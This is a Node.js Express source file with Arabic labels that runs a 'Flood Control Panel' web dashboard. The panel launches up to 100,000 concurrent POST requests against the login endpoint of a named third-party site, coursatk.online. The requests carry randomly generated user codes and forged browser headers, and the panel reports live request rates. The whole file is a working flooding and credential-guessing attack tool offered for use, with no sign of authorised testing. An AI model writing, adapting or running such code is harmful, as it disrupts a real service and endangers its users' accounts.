const express = require('express');
const axios = require('axios');
const { v4: uuidv4 } = require('uuid');
const http = require('http');
const https = require('https');

const app = express();
app.use(express.json());

const PORT = process.env.PORT || 3000;

// Agents مع keepAlive عشان السرعة والاستمرارية
const httpAgent = new http.Agent({ keepAlive: true, maxSockets: 150 });
const httpsAgent = new https.Agent({ keepAlive: true, maxSockets: 150 });

let isRunning = false;
let totalSent = 0;
let totalSuccess = 0;
let totalFail = 0;
let startTime = null;

let config = {
  totalRequests: 5000,
  concurrency: 40,
  delayMs: 50
};

function randomUserCode() {
  return Math.floor(100000000 + Math.random() * 900000000).toString();
}

function randomUUID() {
  return uuidv4().replace(/-/g, '');
}

async function sendOne() {
  const user_code = randomUserCode();
  const uuid = randomUUID();

  const headers = {
    'sec-ch-ua-platform': '"Android"',
    'user-agent': 'Mozilla/5.0 (iPhone; CPU iPhone OS 17_7 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/131.0.6778.154 Mobile/15E148 Safari/604.1',
    'accept': 'application/json',
    'sec-ch-ua': '"Android WebView";v="159", "Not/A)Brand";v="8", "Chromium";v="159"',
    'content-type': 'application/json',
    'sec-ch-ua-mobile': '?1',
    'origin': 'https://coursatk.online',
    'x-requested-with': 'com.mycompany.app.soulbrowser',
    'sec-fetch-site': 'same-site',
    'sec-fetch-mode': 'cors',
    'sec-fetch-dest': 'empty',
    'referer': 'https://coursatk.online/',
    'accept-encoding': 'gzip, deflate, br, zstd',
    'accept-language': 'ar-EG,ar;q=0.9,en-EG;q=0.8,en-US;q=0.7,en;q=0.6',
    'priority': 'u=1, i'
  };

  try {
    const res = await axios.post(
      'https://api.coursatk.online/api/v1/user/login',
      { user_code, uuid },
      {
        headers,
        timeout: 12000,
        httpAgent,
        httpsAgent,
        validateStatus: () => true,
        maxRedirects: 0
      }
    );

    totalSent++;
    if (res.status >= 200 && res.status < 500) {
      totalSuccess++;
    } else {
      totalFail++;
    }
  } catch (err) {
    totalSent++;
    totalFail++;
  }
}

async function runAttack() {
  isRunning = true;
  totalSent = 0;
  totalSuccess = 0;
  totalFail = 0;
  startTime = Date.now();

  const { totalRequests, concurrency, delayMs } = config;
  let completed = 0;

  while (isRunning && completed < totalRequests) {
    const batchSize = Math.min(concurrency, totalRequests - completed);
    const promises = [];

    for (let i = 0; i < batchSize; i++) {
      promises.push(sendOne());
    }

    await Promise.all(promises);
    completed += batchSize;

    if (delayMs > 0 && isRunning && completed < totalRequests) {
      await new Promise(r => setTimeout(r, delayMs));
    }
  }

  isRunning = false;
}

// API
app.get('/api/status', (req, res) => {
  const elapsed = startTime ? ((Date.now() - startTime) / 1000).toFixed(1) : 0;
  const rps = elapsed > 0 ? (totalSent / elapsed).toFixed(1) : 0;

  res.json({
    isRunning,
    totalSent,
    totalSuccess,
    totalFail,
    elapsed,
    rps,
    config
  });
});

app.post('/api/start', (req, res) => {
  if (isRunning) {
    return res.status(400).json({ error: 'Already running' });
  }

  const body = req.body || {};
  config = {
    totalRequests: Math.min(parseInt(body.totalRequests) || 5000, 100000),
    concurrency: Math.min(parseInt(body.concurrency) || 40, 80),
    delayMs: Math.max(parseInt(body.delayMs) || 50, 0)
  };

  runAttack();
  res.json({ ok: true, config });
});

app.post('/api/stop', (req, res) => {
  isRunning = false;
  res.json({ ok: true });
});

// لوحة التحكم
app.get('/', (req, res) => {
  res.send(`<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Flood Control</title>
  <style>
    *{box-sizing:border-box;margin:0;padding:0}
    body{font-family:system-ui,sans-serif;background:#0b1120;color:#e2e8f0;min-height:100vh;display:flex;align-items:center;justify-content:center;padding:16px}
    .box{background:#1e293b;border-radius:16px;padding:28px;width:100%;max-width:480px;box-shadow:0 10px 40px rgba(0,0,0,.4)}
    h1{text-align:center;color:#38bdf8;margin-bottom:24px;font-size:1.4rem}
    label{display:block;color:#94a3b8;font-size:.85rem;margin-bottom:6px}
    input{width:100%;padding:12px;border-radius:10px;border:1px solid #334155;background:#0f172a;color:#fff;font-size:16px;margin-bottom:16px}
    .row{display:flex;gap:12px}
    .row > div{flex:1}
    .btns{display:flex;gap:10px;margin-top:8px}
    button{flex:1;padding:14px;border:none;border-radius:10px;font-weight:700;font-size:15px;cursor:pointer}
    .start{background:#22c55e;color:#fff}
    .stop{background:#ef4444;color:#fff}
    .status{text-align:center;font-size:1.15rem;font-weight:700;margin:18px 0 14px}
    .on{color:#22c55e}
    .off{color:#f87171}
    .stats{display:grid;grid-template-columns:repeat(3,1fr);gap:10px;text-align:center}
    .stat{background:#0f172a;padding:12px 6px;border-radius:10px}
    .stat b{display:block;font-size:1.35rem;color:#38bdf8}
    .info{text-align:center;margin-top:14px;color:#64748b;font-size:.85rem}
  </style>
</head>
<body>
  <div class="box">
    <h1>Flood Control Panel</h1>

    <label>إجمالي الطلبات</label>
    <input type="number" id="total" value="10000" min="100">

    <div class="row">
      <div>
        <label>Concurrency</label>
        <input type="number" id="conc" value="50" min="1" max="80">
      </div>
      <div>
        <label>Delay (ms)</label>
        <input type="number" id="delay" value="30" min="0">
      </div>
    </div>

    <div class="btns">
      <button class="start" onclick="start()">تشغيل قوي</button>
      <button class="stop" onclick="stop()">إيقاف</button>
    </div>

    <div class="status off" id="st">متوقف</div>

    <div class="stats">
      <div class="stat"><b id="sent">0</b>مرسل</div>
      <div class="stat"><b id="ok">0</b>نجاح</div>
      <div class="stat"><b id="fail">0</b>فشل</div>
    </div>

    <div class="info">
      <span id="rps">0</span> req/s &nbsp;|&nbsp; 
      <span id="time">0</span>s
    </div>
  </div>

  <script>
    async function refresh(){
      try{
        const r = await fetch('/api/status');
        const d = await r.json();
        document.getElementById('st').textContent = d.isRunning ? 'شغال...' : 'متوقف';
        document.getElementById('st').className = 'status ' + (d.isRunning ? 'on' : 'off');
        document.getElementById('sent').textContent = d.totalSent;
        document.getElementById('ok').textContent = d.totalSuccess;
        document.getElementById('fail').textContent = d.totalFail;
        document.getElementById('rps').textContent = d.rps || 0;
        document.getElementById('time').textContent = d.elapsed || 0;
      }catch(e){}
    }

    async function start(){
      await fetch('/api/start',{
        method:'POST',
        headers:{'Content-Type':'application/json'},
        body:JSON.stringify({
          totalRequests: document.getElementById('total').value,
          concurrency: document.getElementById('conc').value,
          delayMs: document.getElementById('delay').value
        })
      });
      refresh();
    }

    async function stop(){
      await fetch('/api/stop',{method:'POST'});
      refresh();
    }

    setInterval(refresh,700);
    refresh();
  </script>
</body>
</html>`);
});

app.listen(PORT, () => {
  console.log('Server ready on port', PORT);
});
